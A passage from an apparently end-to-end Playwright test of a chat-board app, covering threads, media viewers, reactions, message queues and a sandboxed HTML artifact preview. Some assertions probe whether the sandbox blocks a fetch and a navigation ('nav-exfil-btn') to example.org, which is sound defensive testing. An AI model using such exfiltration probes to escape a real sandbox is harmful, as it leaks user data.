      const onViolation = (e) => {
        const directive = e.effectiveDirective || e.violatedDirective || "";
        if (directive.startsWith("connect-src") && String(e.blockedURI || "").includes("example.org")) {
          cspBlockedConnect = true;
        }
      };
      document.addEventListener("securitypolicyviolation", onViolation);
      try {
        await fetch("https://example.org/");
        checks.push("fetch-blocked:fail");
      } catch {
        // Yield one tick so Chromium delivers the queued securitypolicyviolation event.
        await new Promise((r) => setTimeout(r, 0));
        checks.push(cspBlockedConnect ? "fetch-blocked:ok" : "fetch-blocked:network-only");
      } finally {
        document.removeEventListener("securitypolicyviolation", onViolation);
      }
      document.getElementById("sandbox-check").textContent = checks.join(" · ");
    })();
  </script>
</body>
</html>`,
      "utf8"
    );
    child.send({ workspace: subject.slug, own: workspace.slug, previewUrl: base });
    const rootRow = feed.locator("article[data-seq='1']");
    await rootRow.getByText("Coordinator", { exact: true }).waitFor();
    const thumb = rootRow.getByRole("img", { name: "setup-guide.png" });
    await thumb.evaluate((el) => el.decode());
    await rm(path.join(workspace.workspace_path, "setup-guide.png"));
    await rm(path.join(workspace.workspace_path, ".context/verification-dashboard.html"));
    const clip = rootRow.locator("video");
    await clip.evaluate(async (el) => {
      await el.play();
      el.pause();
      el.currentTime = 2;
      await new Promise((resolve) => el.addEventListener("seeked", resolve, { once: true }));
    });
    const box = page.getByRole("dialog");
    const openThumb = rootRow.getByRole("button", { name: "Enlarge setup-guide.png" });
    assert.equal(await rootRow.locator("figcaption").count(), 0);
    assert.equal(
      await rootRow.getByRole("button", { name: "desktop.jpg", exact: true }).count(),
      1
    );
    await rootRow.getByRole("button", { name: "desktop.jpg", exact: true }).click();
    await box.getByText("3 / 3").waitFor();
    await page.keyboard.press("ArrowRight");
    await box.getByText("1 / 3").waitFor();
    await box.getByRole("button", { name: "Next media" }).click();
    await box.locator("video").waitFor();
    await dismiss(page, box);
    await rootRow.getByRole("button", { name: "Enlarge walkthrough.webm" }).click();
    await box.getByText("2 / 3").waitFor();
    await box.getByRole("button", { name: "Show desktop.jpg" }).click();
    await box.getByRole("img", { name: "desktop.jpg", exact: true }).evaluate((el) => el.decode());
    const download = page.waitForEvent("download");
    await box.getByRole("button", { name: "Download" }).click();
    assert.equal((await download).suggestedFilename(), "desktop.jpg");
    const displayed = box.getByRole("img", { name: "desktop.jpg", exact: true });
    const fitWidth = (await displayed.boundingBox()).width;
    await displayed.dblclick();
    await box.getByRole("button", { name: "Fit image" }).waitFor();
    assert.ok((await displayed.boundingBox()).width > fitWidth);
    await box.getByRole("button", { name: "Fit image" }).click();
    await box.getByRole("button", { name: "Zoom in" }).click();
    assert.ok((await displayed.boundingBox()).width > fitWidth);
    await box.getByRole("button", { name: "Fit image" }).waitFor();
    await page.keyboard.press("ArrowRight");
    await box.getByRole("button", { name: "View at 100%" }).waitFor();
    await dismiss(page, box);
    await openThumb.click();
    await page.waitForFunction(() => document.activeElement?.closest('[role="dialog"]'));
    await page
      .getByRole("dialog")
      .getByRole("img", { name: "setup-guide.png" })
      .evaluate((el) => el.decode());
    await dismiss(page, page.getByRole("dialog"));

    // Interactive HTML Artifact visual preview card -> clean centered modal, live JS + sandbox isolation, Fullscreen, and Mobile Sheet.
    const artifactCard = rootRow.locator('[data-no-thread-open="true"]');
    const artifactOpenBtn = rootRow.getByRole("button", {
      name: "Open Release Verification Dashboard",
    });
    await artifactOpenBtn.waitFor();
    // Card renders a script-disabled miniature preview iframe (`sandbox=""` inside `frame-src 'none'` host) and clean extracted title before clicking.
    const cardThumbFrame = artifactCard.locator('iframe[sandbox=""]');
    await cardThumbFrame.waitFor();
    assert.equal(await artifactCard.locator('iframe[sandbox="allow-scripts"]').count(), 0);
    const cardThumbDoc = artifactCard
      .frameLocator('iframe[sandbox=""]')
      .frameLocator("#deus-artifact");
    await cardThumbDoc.getByRole("heading", { name: "Release Verification Dashboard" }).waitFor();
    assert.equal(await cardThumbDoc.locator("meta[http-equiv]").count(), 1); // Only our CSP meta remains; all refresh bypasses stripped by DOMParser.
    assert.equal(
      await artifactCard
        .getByText(/Interactive HTML|Sandboxed|verification-dashboard\.html/)
        .count(),
      0
    );
    if (process.env.DEUS_ARTIFACT_SCREENSHOTS) {
      await mkdir(process.env.DEUS_ARTIFACT_SCREENSHOTS, { recursive: true });
      for (const colorScheme of ["dark", "light"]) {
        await page.emulateMedia({ colorScheme });
        await page.waitForFunction(
          (theme) => document.documentElement.classList.contains(theme),
          colorScheme
        );
        await cardThumbDoc.locator(`html[data-theme="${colorScheme}"]`).waitFor();
        await page.screenshot({
          path: path.join(
            process.env.DEUS_ARTIFACT_SCREENSHOTS,
            "board-card-" + colorScheme + ".png"
          ),
          animations: "disabled",
          style: ".tsqd-parent-container{visibility:hidden!important}",
        });
      }
      await page.emulateMedia({ colorScheme: "dark" });
      await page.waitForFunction(() => document.documentElement.classList.contains("dark"));
    }
    await artifactOpenBtn.click();
    const artifactDialog = page.getByRole("dialog");
    await artifactDialog.getByRole("heading", { name: "Release Verification Dashboard" }).waitFor();
    // Preview-only modal has no Source tab, Copy HTML, or dev metadata jargon.
    assert.equal(
      await artifactDialog.getByRole("button", { name: "Source", exact: true }).count(),
      0
    );
    assert.equal(
      await artifactDialog.getByText(/Sandboxed|verification-dashboard\.html/).count(),
      0
    );
    const artifactIframe = artifactDialog.locator('iframe[sandbox="allow-scripts"]');
    await artifactIframe.waitFor();
    const frame = artifactDialog
      .frameLocator('iframe[sandbox="allow-scripts"]')
      .frameLocator("#deus-artifact");
    await frame
      .locator("#sandbox-check")
      .filter({ hasText: "opaque-origin:ok · parent-blocked:ok · fetch-blocked:ok" })
      .waitFor();
    // Embedded offline data-URL image renders inside the nested interactive host CSP.
    assert.equal(
      await frame
        .locator("#embedded-data-img")
        .evaluate((img) => img.complete && img.naturalWidth > 0),
      true,
      "Embedded data-URL image loads inside interactive artifact frame"
    );
    // Measure centered geometry after the dialog entrance animation settles.
    await artifactDialog.evaluate((el) =>
      Promise.all(el.getAnimations().map((a) => a.finished.catch(() => {})))
    );
    const normalDialogBox = await artifactDialog.boundingBox();
    assert.ok(
      normalDialogBox.x > 0 &&
        Math.abs(2 * normalDialogBox.x + normalDialogBox.width - page.viewportSize().width) < 2,
      "Desktop artifact modal is centered"
    );
    await frame.locator("#inc-btn").click();
    assert.equal(await frame.locator("#count").textContent(), "1");
    await frame.locator("#tab-findings").click();
    await frame.locator("#panel-findings").getByText("Finding #1").waitFor();
    await frame.locator("#tab-overview").click();
    if (process.env.DEUS_ARTIFACT_SCREENSHOTS) {
      await page.screenshot({
        path: path.join(process.env.DEUS_ARTIFACT_SCREENSHOTS, "artifact-modal-dark.png"),
        animations: "disabled",
        style: ".tsqd-parent-container{visibility:hidden!important}",
      });
    }
    // Theme switch updates iframe live via postMessage without resetting JS counter state.
    await page.emulateMedia({ colorScheme: "light" });
    await page.waitForFunction(() => document.documentElement.classList.contains("light"));
    await frame.locator("#theme-readout").filter({ hasText: "light" }).waitFor();
    assert.equal(await frame.locator("#count").textContent(), "1");
    if (process.env.DEUS_ARTIFACT_SCREENSHOTS) {
      await page.screenshot({
        path: path.join(process.env.DEUS_ARTIFACT_SCREENSHOTS, "artifact-modal-light.png"),
        animations: "disabled",
        style: ".tsqd-parent-container{visibility:hidden!important}",
      });
    }
    await page.emulateMedia({ colorScheme: "dark" });
    await page.waitForFunction(() => document.documentElement.classList.contains("dark"));
    // Fullscreen toggle expands and restores the modal
    await artifactDialog.getByRole("button", { name: "Fullscreen", exact: true }).click();
    await until(
      async () => (await artifactDialog.boundingBox()).width > normalDialogBox.width + 100,
      4000,
      "artifact modal fullscreen expand"
    );
    await artifactDialog.getByRole("button", { name: "Exit fullscreen", exact: true }).click();
    await until(
      async () => Math.abs((await artifactDialog.boundingBox()).width - normalDialogBox.width) < 4,
      4000,
      "artifact modal fullscreen restore"
    );
    // Pressing Escape while focus is inside the sandboxed iframe closes the modal cleanly.
    await frame.locator("#inc-btn").focus();
    await page.keyboard.press("Escape");
    await artifactDialog.waitFor({ state: "detached" });

    // Self-navigation (location.replace) inside an interactive artifact is blocked by the outer frame-src 'none' CSP with zero network requests.
    const leakedUrls = [];
    const onRequest = (req) => {
      if (req.url().includes("example.org")) leakedUrls.push(req.url());
    };
    const cspNavBlocked = new Promise((resolve) => {
      const onConsole = (msg) => {
        if (msg.text().includes("frame-src 'none'") && msg.text().includes("example.org")) {
          page.off("console", onConsole);
          resolve(true);
        }
      };
      page.on("console", onConsole);
    });
    page.on("request", onRequest);
    await artifactOpenBtn.click();
    await artifactDialog
      .frameLocator('iframe[sandbox="allow-scripts"]')
      .frameLocator("#deus-artifact")
      .locator("#nav-exfil-btn")
      .click({ force: true });
    await Promise.race([
      cspNavBlocked,
      new Promise((_, reject) =>
        setTimeout(() => reject(new Error("Expected frame-src CSP block on self-navigation")), 4000)
      ),
    ]);
    assert.deepEqual(leakedUrls, [], "Self-navigation must emit zero external network requests");
    page.off("request", onRequest);
    await artifactDialog.getByRole("button", { name: "Close", exact: true }).click();
    await artifactDialog.waitFor({ state: "detached" });

    // Mobile Sheet check for HTML Artifact
    await page.setViewportSize({ width: 390, height: 844 });
    await artifactOpenBtn.click();
    const mobileSheet = page.getByRole("dialog");
    await mobileSheet.getByRole("heading", { name: "Release Verification Dashboard" }).waitFor();
    assert.equal(await mobileSheet.getByRole("button", { name: "Fullscreen" }).count(), 0);
    assert.equal(await mobileSheet.getByRole("button", { name: "Source" }).count(), 0);
    const mobileFrame = mobileSheet.locator('iframe[sandbox="allow-scripts"]');
    await mobileSheet
      .frameLocator('iframe[sandbox="allow-scripts"]')
      .frameLocator("#deus-artifact")
      .locator("#sandbox-check")
      .filter({ hasText: "opaque-origin:ok" })
      .waitFor();
    const mobileFrameBox = await mobileFrame.boundingBox();
    assert.ok(
      mobileFrameBox && mobileFrameBox.width >= 380 && mobileFrameBox.height > 400,
      `Mobile sheet iframe fills viewport (got ${JSON.stringify(mobileFrameBox)})`
    );
    if (process.env.DEUS_ARTIFACT_SCREENSHOTS) {
      await mobileSheet.evaluate(async (el) => {
        await Promise.all(el.getAnimations().map((a) => a.finished.catch(() => {})));
        await new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r)));
      });
      await page.screenshot({
        path: path.join(process.env.DEUS_ARTIFACT_SCREENSHOTS, "artifact-sheet-mobile.png"),
        animations: "disabled",
        style: ".tsqd-parent-container{visibility:hidden!important}",
      });
    }
    await mobileSheet.getByRole("button", { name: "Close", exact: true }).click();
    await mobileSheet.waitFor({ state: "detached" });
    await page.setViewportSize({ width: 1440, height: 900 });
    // Alone, the channel stops at a width that reads well. Beside the panel it has its share.
    const channelWidth = () => feed.evaluate((el) => Math.round(el.getBoundingClientRect().width));
    const panel = page.getByRole("complementary", { name: "Board panel" });
    await panel.waitFor();
    await page.getByRole("button", { name: "Hide panel" }).click();
    await until(async () => (await channelWidth()) === 880, 4000, "the channel on its own");

    if (process.env.DEUS_BOARD_SCREENSHOTS) {
      for (const colorScheme of ["dark", "light"]) {
        await page.emulateMedia({ colorScheme });
        await page.waitForFunction(
          (theme) => document.documentElement.classList.contains(theme),
          colorScheme
        );
        await page.screenshot({
          style: ".tsqd-parent-container{visibility:hidden!important}",
          path: path.join(process.env.DEUS_BOARD_SCREENSHOTS, "board-" + colorScheme + ".png"),
          animations: "disabled",
        });
      }
      await page.emulateMedia({ colorScheme: "dark" });
    }
    assert.equal(await rootRow.getByRole("link").count(), 0);
    await feed.getByText("Today", { exact: true }).waitFor();
    const boardType = await rootRow
      .locator(".markdown-content p")
      .first()
      .evaluate((el) => [getComputedStyle(el).fontSize, getComputedStyle(el).lineHeight]);
    await rootRow.hover();
    await rootRow.getByRole("button", { name: "Reply in thread" }).click();
    const thread = page.getByRole("complementary", { name: "Thread" });
    // Opening an artifact modal from inside the thread and pressing Escape closes only the modal, not the thread pane.
    await thread.getByRole("button", { name: "Open Release Verification Dashboard" }).click();
    const threadArtifactDialog = page.getByRole("dialog");
    await threadArtifactDialog
      .getByRole("heading", { name: "Release Verification Dashboard" })
      .waitFor();
    await threadArtifactDialog
      .frameLocator('iframe[sandbox="allow-scripts"]')
      .frameLocator("#deus-artifact")
      .locator("#sandbox-check")
      .filter({ hasText: "fetch-blocked:ok" })
      .waitFor();
    await page.keyboard.press("Escape");
    await threadArtifactDialog.waitFor({ state: "detached" });
    assert.equal(await thread.count(), 1, "Escape on artifact modal keeps ThreadPane open");
    const reply = thread.getByRole("textbox", { name: "Reply…" });
    await checkComposerFocus(reply);
    const divider = page.getByRole("separator").and(page.locator("[data-slot=resizable-handle]"));
    await divider.waitFor({ state: "attached" });
    assert.equal(Number(await divider.getAttribute("aria-valuenow")), 55);
    await divider.focus();
    await page.keyboard.press("ArrowLeft");
    await until(
      async () => Number(await divider.getAttribute("aria-valuenow")) < 55,
      4000,
      "workspace keyboard resize"
    );
    const keyboardWidth = Number(await divider.getAttribute("aria-valuenow"));
    const handle = await divider.boundingBox();
    const y = handle.y + handle.height / 2;
    await page.mouse.move(handle.x, y);
    await page.mouse.down();
    await page.mouse.move(handle.x + 38, y, { steps: 5 });
    await page.mouse.up();
    const savedWidth = Number(await divider.getAttribute("aria-valuenow"));
    assert.ok(savedWidth > keyboardWidth);
    await reply.evaluate(
      (el, png) => {
        const bytes = Uint8Array.from(atob(png), (c) => c.charCodeAt(0));
        const clipboardData = new DataTransfer();
        clipboardData.items.add(new File([bytes], "review.png", { type: "image/png" }));
        el.dispatchEvent(
          new ClipboardEvent("paste", { clipboardData, bubbles: true, cancelable: true })
        );
      },
      await readFile(screenshotFile, "base64")
    );
    await thread.getByRole("button", { name: "Preview image review.png" }).waitFor();
    await reply.fill(question);
    await reply.press("Enter");
    const queuedReceipt = thread.getByRole("link", {
      name: "Queued for Coordinator · Release room",
    });
    await queuedReceipt.waitFor();
    // Losing a queued send leaves the board copy. Only the person's explicit retry delivers it.
    assert.equal(
      await thread.locator("article[data-seq='2'] [data-slot=avatar].rounded-full").count(),
      1
    );
    assert.equal(await thread.locator("article[data-seq='1'] [data-board-avatar=bot]").count(), 1);
    await queuedReceipt.hover();
    await page.getByRole("tooltip", { name: "Queued for Coordinator · Release room" }).waitFor();
    assert.equal(
      await page.locator('[data-slot="tooltip-content"] > [data-board-avatar="bot"]').count(),
      1
    );
    if (process.env.DEUS_BOARD_SCREENSHOTS) {
      for (const theme of ["dark", "light"]) {
        await page.emulateMedia({ colorScheme: theme });
        await page.locator("html." + theme).waitFor();
        await queuedReceipt.hover();
        await page
          .getByRole("tooltip", { name: "Queued for Coordinator · Release room" })
          .waitFor();
        await page.screenshot({
          path: path.join(process.env.DEUS_BOARD_SCREENSHOTS, "queued-tooltip-" + theme + ".png"),
          animations: "disabled",
        });
      }
      await page.emulateMedia({ colorScheme: "dark" });
    }
    await page.mouse.move(10, 10, { steps: 3 });
    const queued = (await host.read("queuedMessages", { sessionId: sid })).items[0];
    await host.write("removeQueuedMessage", { sessionId: sid, id: queued.id });
    await thread.getByRole("status").filter({ hasText: "Not delivered:" }).waitFor();
    if (process.env.DEUS_BOARD_SCREENSHOTS) {
      for (const theme of ["dark", "light"]) {
        await page.emulateMedia({ colorScheme: theme });
        await page.locator("html." + theme).waitFor();
        await page.screenshot({
          path: path.join(
            process.env.DEUS_BOARD_SCREENSHOTS,
            "not-delivered-thread-" + theme + ".png"
          ),
          animations: "disabled",
        });
      }
      await page.emulateMedia({ colorScheme: "dark" });
    }
    await thread.getByRole("button", { name: "Send again" }).click();
    await thread.getByRole("link", { name: "Queued for Coordinator · Release room" }).waitFor();
    child.send("release");
    const sentReceipt = thread.getByRole("link", { name: "Sent to Coordinator · Release room" });
    await sentReceipt.waitFor();
    await thread.getByText(/The release captain can review it today/).waitFor();
    await thread.locator("span.rounded-full").filter({ hasText: /^@/ }).waitFor();
    const delivered = thread.locator("article[data-seq='2']");
    await delivered.getByRole("button", { name: "Eyes, 1 reaction · Coordinator" }).waitFor();
    // Clicking plain body text inside the Thread pane must not hijack or close the open thread.
    const threadUrlBeforeClick = page.url();
    await delivered.locator(".markdown-content p").first().click();
    assert.equal(page.url(), threadUrlBeforeClick);
    const trigger = rootRow.getByRole("button", { name: "Add reaction" });
    await trigger.focus();
    await page.keyboard.press("Enter");
    const picker = page.getByRole("dialog", { name: "Choose a reaction" });
    await picker.getByRole("button", { name: "Thumbs up" }).focus();
    await page.keyboard.press("Enter");
    const combined = { name: "Thumbs up, 2 reactions · You, Coordinator", pressed: true };
    const pill = thread.getByRole("button", combined);
    await pill.hover();
    await page.getByRole("tooltip", { name: "2 reactions · You, Coordinator" }).waitFor();
    assert.equal(await pill.textContent(), "👍2");
    if (process.env.DEUS_BOARD_SCREENSHOTS) {
      await page.mouse.move(10, 10, { steps: 3 });
      await page
        .getByRole("tooltip", { name: "2 reactions · You, Coordinator" })
        .waitFor({ state: "detached" });
      for (const theme of ["dark", "light"]) {
        await page.emulateMedia({ colorScheme: theme });
        await page.locator("html." + theme).waitFor();
        await sentReceipt.hover();
        await page.getByRole("tooltip", { name: "Sent to Coordinator · Release room" }).waitFor();
        await page.screenshot({
          path: path.join(process.env.DEUS_BOARD_SCREENSHOTS, "sent-tooltip-" + theme + ".png"),
          animations: "disabled",
        });
      }
      await page.mouse.move(10, 10, { steps: 3 });
      await trigger.click();
      for (const theme of ["dark", "light"]) {
        await page.emulateMedia({ colorScheme: theme });
        await page.locator("html." + theme).waitFor();
        await page.screenshot({
          path: path.join(process.env.DEUS_BOARD_SCREENSHOTS, "reactions-" + theme + ".png"),
          animations: "disabled",
        });
      }
      await page.keyboard.press("Escape");
      await page.emulateMedia({ colorScheme: "dark" });
    }
    const subjectChip = thread
      .locator("article[data-seq='3']")
      .getByRole("link", { name: "Open workspace, Mobile verification" });
    assert.ok((await subjectChip.getAttribute("href")).includes(subject.id));
    await thread.getByRole("link", { name: "Release notes" }).click();
    assert.equal(await page.evaluate(() => window.lastExternalUrl), "https://example.org/releases");
    await thread.getByRole("link", { name: "Live preview" }).click();
    await page.waitForFunction(
      async ({ id, url }) => {
        const { workspaceLayoutActions } =
          await import("/src/features/workspace/store/workspaceLayoutStore.ts");
        const { workspaceTabs, activeWorkspaceTabId } = workspaceLayoutActions.getLayout(id);
        return workspaceTabs.some(
          (t) => t.id === activeWorkspaceTabId && t.kind === "browser" && t.url === url
        );
      },
      { id: subject.id, url: base }
    );
    await page.goto(base + "b/" + board.id + "?thread=1");
    const desktopFile = await openBoardReport(page, reportTitle);
    await page.mouse.click(5, 5);
    await desktopFile.waitFor({ state: "detached" });
    await openBoardReport(page, reportTitle);
    await dismiss(page, desktopFile);
    await openBoardReport(page, reportTitle);
    const bounds = await desktopFile.boundingBox();
    assert.ok(
      bounds.x > 0 && Math.abs(2 * bounds.x + bounds.width - page.viewportSize().width) < 2
    );
    await desktopFile.getByRole("button", { name: "Open in workspace" }).click();
    await page.getByRole("heading", { name: reportTitle, exact: true }).waitFor();
    assert.equal(await desktopFile.count(), 0);
    await page.goto(base + "b/" + board.id + "?thread=1");
    await thread.getByRole("button", { name: "Enlarge icon.png", exact: true }).waitFor();
    assert.equal(await thread.getByRole("button", { name: "icon.png", exact: true }).count(), 1);
    await thread.getByRole("button", { name: "boards.ts backend/api", exact: true }).waitFor();
    await thread.getByRole("button", { name: "boards.ts shared/api", exact: true }).waitFor();
    await thread.getByRole("button", { name: "icon.png", exact: true }).click();
    await desktopFile.getByRole("img", { name: "icon.png" }).evaluate((el) => el.decode());
    await desktopFile.getByRole("button", { name: "Open in workspace" }).click();
    await page.getByRole("button", { name: "Show in Files" }).waitFor();
    await page.getByRole("button", { name: "Open preview" }).click();
    const preview = await page.waitForFunction(async (id) => {
      const { workspaceLayoutActions: layout } =
        await import("/src/features/workspace/store/workspaceLayoutStore.ts");
      const { workspaceTabs, activeWorkspaceTabId } = layout.getLayout(id);
      const tab = workspaceTabs.find((t) => t.id === activeWorkspaceTabId);
      return tab?.kind === "browser" && tab.url;
    }, subject.id);
    const image = await page.request.get(await preview.jsonValue());
    assert.equal(image.headers()["content-type"], "image/png");
    assert.deepEqual(
      await image.body(),
      await readFile(path.join(subject.workspace_path, "icon.png"))
    );
    await page.goto(base + "b/" + board.id + "?thread=1");
    const outside = thread.getByRole("button", { name: "outside.md" });
    assert.ok(await outside.isDisabled());
    await thread.getByRole("button", { name: "linked.md" }).click();
    await desktopFile.getByText("Invalid file path", { exact: true }).waitFor();
    await desktopFile.getByRole("button", { name: "Close", exact: true }).click();
    await page.waitForFunction(() => document.activeElement?.textContent === "linked.md");
    await thread.getByRole("button", { name: "moved.md" }).click();
    await desktopFile.getByText("This file isn't in Mobile verification any more.").waitFor();
    await desktopFile.getByRole("button", { name: "Close", exact: true }).click();
    // The panel's rows open what they name: the chat the board's messages go to, and a workspace.
    const opened = (id) =>
      until(
        () =>
          page.evaluate(async (id) => {
            const { useWorkspaceStore } = await import("/src/features/workspace/store/index.ts");
            return useWorkspaceStore.getState().selectedWorkspaceId === id;
          }, id),
        5000,
        "open the named workspace"
      );
    const showPanel = page.getByRole("button", { name: "Show panel" });
    await showPanel.click();
    await panel.getByRole("button", { name: /^Coordinator/ }).click();
    await opened(board.workspace_id);
    await page.getByRole("tab", { name: /Release room/, selected: true }).waitFor();
    await page.goBack();
    await panel.getByRole("button", { name: /^Mobile verification/ }).click();
    await opened(subject.id);
    await page.goto(base + "b/" + board.id + "?thread=1");
    assert.equal(
      (await host.read("boardThread", { boardId: board.id, thread: 1 })).replies.length,
      2
    );
    assert.equal(Number(await divider.getAttribute("aria-valuenow")), savedWidth);
    await thread.getByRole("link", { name: "Sent to Coordinator · Release room" }).click();
    const chatType = await page
      .getByText("The release checklist is ready.", { exact: true })
      .first()
      .evaluate((el) => [getComputedStyle(el).fontSize, getComputedStyle(el).lineHeight]);
    assert.deepEqual(boardType, chatType);
    await page.getByRole("log").getByRole("button", { name: "Read the release report" }).click();
    await page.getByRole("heading", { name: "Release verification", exact: true }).waitFor();
    await page.setViewportSize({ width: 390, height: 844 });
    await page.locator("#mobile-panel-chat").waitFor();
    assert.equal(await desktopFile.count(), 0);
    await page.setViewportSize({ width: 1440, height: 900 });
    await page.getByRole("tab", { name: "report.md", selected: true }).waitFor();
    await page
      .getByText(/From #release-desk · thread 1/)
      .first()
      .waitFor();
    const chatBox = page.locator('[data-slot="main-content"] textarea').first();
    await checkComposerFocus(chatBox);
    const sendChat = async (text) => {
      await chatBox.fill(text);
      await chatBox.press("Enter");
    };

    // The chat can work in Plan, but a delivery needs a turn that can answer the person.
    const idle = () =>
      until(async () => (await host.read("session", { sessionId: sid })).status === "idle");
    await idle();
    const outcome = await fixtureMessage(child, 18000, () => sendChat("/plan " + planPrompt));
    assert.equal(outcome, "read-in-plan");
    await boardRow.click();
    const channel = page.getByRole("textbox", { name: "Message #release-desk" });
    // @ completes a board workspace's name into the sentence: typing filters, Escape closes,
    // Shift+Enter and Shift+Tab pass through, and a name that does not fit is not inserted.
    const tags = page.getByRole("listbox", { name: "Workspaces on this board" });
    const option = tags.getByRole("option", { name: /^Mobile verification/ });
    await channel.focus();
    await page.keyboard.type("@zz");
    await page.getByRole("status").filter({ hasText: "No workspace matches" }).waitFor();
    await page.keyboard.press("Backspace");
    await page.keyboard.press("Backspace");
    await option.waitFor();
    await dismiss(page, tags);
    assert.equal(await channel.inputValue(), "@");
    // The next edit reopens it, and a later one does not close it again.
    await page.keyboard.type("M");
    await option.waitFor();
    await page.keyboard.press("Backspace");
    await option.waitFor();
    await channel.fill("@Mob");
    await option.waitFor();
    await page.keyboard.press("Shift+Enter");
    assert.equal(await channel.inputValue(), "@Mob\n");
    await page.keyboard.press("Backspace");
    await option.waitFor();
    await page.keyboard.press("Shift+Tab");
    assert.equal(await channel.evaluate((el) => el === document.activeElement), false);
    const full = "x".repeat(7990) + " @Mob";
    await channel.fill(full);
    await option.waitFor();
    await page.keyboard.press("Enter");
    assert.equal(await channel.inputValue(), full);
    await option.waitFor();
    await page.keyboard.press("Tab");
    assert.equal(await channel.evaluate((el) => el === document.activeElement), false);
    assert.equal(await channel.inputValue(), full);
    await channel.fill("");
    const mentionButton = page.getByRole("button", { name: "Mention a workspace" });
    await mentionButton.click();
    await option.waitFor();
    // With the list open, the @ button closes it rather than starting a second mention.
    await mentionButton.click();
    await tags.waitFor({ state: "detached" });
    assert.equal(await channel.inputValue(), "@");
    await channel.fill("");
    await mentionButton.click();
    await page.keyboard.type("mob");
    await tags.getByRole("option", { name: /^Mobile verification/, selected: true }).waitFor();
    await page.keyboard.press("Enter");
    await tags.waitFor({ state: "detached" });
    assert.equal(await channel.inputValue(), "@Mobile verification ");
    await page.keyboard.type(handoff);
    await channel.press("Enter");
    const refused = feed.locator("article[data-seq]").filter({ hasText: handoff });
    await refused.locator("span.rounded-full", { hasText: "@Mobile verification" }).waitFor();
    await refused.getByText(/Turn Plan off there with \/plan.*then choose Send again/).waitFor();
    if (process.env.DEUS_BOARD_SCREENSHOTS) {
      await rootRow.hover();
      for (const theme of ["dark", "light"]) {
        await page.emulateMedia({ colorScheme: theme });
        await page.locator("html." + theme).waitFor();
        await rootRow.hover();
        await page.screenshot({
          path: path.join(
            process.env.DEUS_BOARD_SCREENSHOTS,
            "not-delivered-channel-" + theme + ".png"
          ),
          animations: "disabled",
        });
      }
      await page.emulateMedia({ colorScheme: "dark" });
    }
    assert.equal((await host.read("queuedMessages", { sessionId: sid })).items.length, 0);
    child.send("finish-plan");
    await idle();
    // Clicking plain body text on a channel row opens its thread.
    await rootRow.locator(".markdown-content p").first().click();
    await thread.getByRole("link", { name: "Sent to Coordinator · Release room" }).click();
    const planChip = page.getByRole("button", { name: "Exit plan mode", exact: true });
    await planChip.waitFor();
    await sendChat("/plan");
    await planChip.waitFor({ state: "hidden" });
    await sendChat("Resume full access");
    await page.getByText("Resume full access", { exact: true }).first().waitFor();
    await idle();
    await boardRow.click();
    await refused.getByRole("button", { name: "Send again" }).click();
    await refused.getByRole("link", { name: "Sent to Coordinator · Release room" }).waitFor();
    await refused.getByRole("button", { name: /1 reply/ }).waitFor();
    // Unopened thread with a new reply shows the unread dot; already-viewed thread #1 does not.
    await refused.locator("[aria-label='Unread replies']").waitFor();
    assert.equal(await rootRow.locator("[aria-label='Unread replies']").count(), 0);
    if (process.env.DEUS_BOARD_SCREENSHOTS) {
      for (const theme of ["dark", "light"]) {
        await page.emulateMedia({ colorScheme: theme });
        await page.locator("html." + theme).waitFor();
        await page.screenshot({
          style: ".tsqd-parent-container{visibility:hidden!important}",
          path: path.join(process.env.DEUS_BOARD_SCREENSHOTS, "unread-reply-" + theme + ".png"),
          animations: "disabled",
        });
      }
      await page.emulateMedia({ colorScheme: "dark" });
    }
    await refused.getByRole("button", { name: /1 reply/ }).click();
    await thread.getByText("The handoff is ready.", { exact: true }).waitFor();
    assert.equal(await refused.locator("[aria-label='Unread replies']").count(), 0);
    // Closing the thread keeps it seen.
    await page.getByRole("button", { name: "Close thread" }).click();
    await thread.waitFor({ state: "detached" });
    assert.equal(await refused.locator("[aria-label='Unread replies']").count(), 0);
    await refused.getByRole("button", { name: /1 reply/ }).click();
    await thread.getByText("The handoff is ready.", { exact: true }).waitFor();

    const mobile = await browser.newContext({
      viewport: { width: 390, height: 844 },
      isMobile: true,
      hasTouch: true,
    });
    const phone = await mobile.newPage();
    await phone.goto(base + "s/local/w/" + workspace.id + "?session=" + sid);
    await phone.getByRole("log").waitFor();
    // This reader already has the report open in a desktop tab, with another file selected.
    await phone.evaluate(async (id) => {
      const { workspaceLayoutActions: layout } =
        await import("/src/features/workspace/store/workspaceLayoutStore.ts");
      layout.openFileTab(id, ".context/report.md");
      layout.openFileTab(id, "prior.md");
    }, workspace.id);
    await checkPhoneChatFile(phone);
    await phone.getByRole("button", { name: "Read the release report" }).tap();
    const chatFile = phone.getByRole("dialog");
    await chatFile.getByRole("heading", { name: "Release verification" }).waitFor();
    await phone.setViewportSize({ width: 1440, height: 900 });
    await phone.locator('[role="tab"]').filter({ hasText: "prior.md" }).waitFor();
    assert.ok(await chatFile.isVisible());
    await phone.goBack();
    await chatFile.waitFor({ state: "detached" });
    await phone.getByRole("tab", { name: "prior.md", selected: true }).waitFor();
    await phone.getByRole("tab", { name: "report.md", selected: false }).waitFor();
    await phone.setViewportSize({ width: 390, height: 844 });
    await phone.goto(base + "b/" + board.id + "?thread=1");
    await phone
      .getByRole("complementary", { name: "Thread" })
      .getByText(/release captain/)
      .waitFor();
    const phoneThread = phone.getByRole("complementary", { name: "Thread" });
    await phone.setViewportSize({ width: 320, height: 675 });
    await phoneThread.getByRole("button", { name: "1 question", exact: true }).waitFor();
    await phone.setViewportSize({ width: 390, height: 844 });
    await phoneThread.getByRole("button", combined).tap();
    await rootRow
      .getByRole("button", { name: "Thumbs up, 1 reaction · Coordinator", pressed: false })
      .waitFor();
    const phoneReply = phoneThread.locator("article[data-seq='2']");
    await phoneReply.getByRole("button", { name: "Add reaction" }).tap();
    if (process.env.DEUS_BOARD_SCREENSHOTS) {
      await phone.screenshot({
        path: path.join(process.env.DEUS_BOARD_SCREENSHOTS, "reactions-mobile.png"),
        animations: "disabled",
      });
    }
    await phone
      .getByRole("dialog", { name: "Choose a reaction" })
      .getByRole("button", { name: "Heart" })
      .tap();
    await phoneReply
      .getByRole("button", { name: "Heart, 1 reaction · You", pressed: true })
      .waitFor();
    if (process.env.DEUS_BOARD_SCREENSHOTS) {
      const posted = phone
        .getByRole("complementary", { name: "Thread" })
        .getByRole("img", { name: "review.png" });
      await posted.scrollIntoViewIfNeeded();
      await posted.evaluate((el) => el.decode());
      await phone.screenshot({
        style: ".tsqd-parent-container{visibility:hidden!important}",
        path: path.join(process.env.DEUS_BOARD_SCREENSHOTS, "board-mobile.png"),
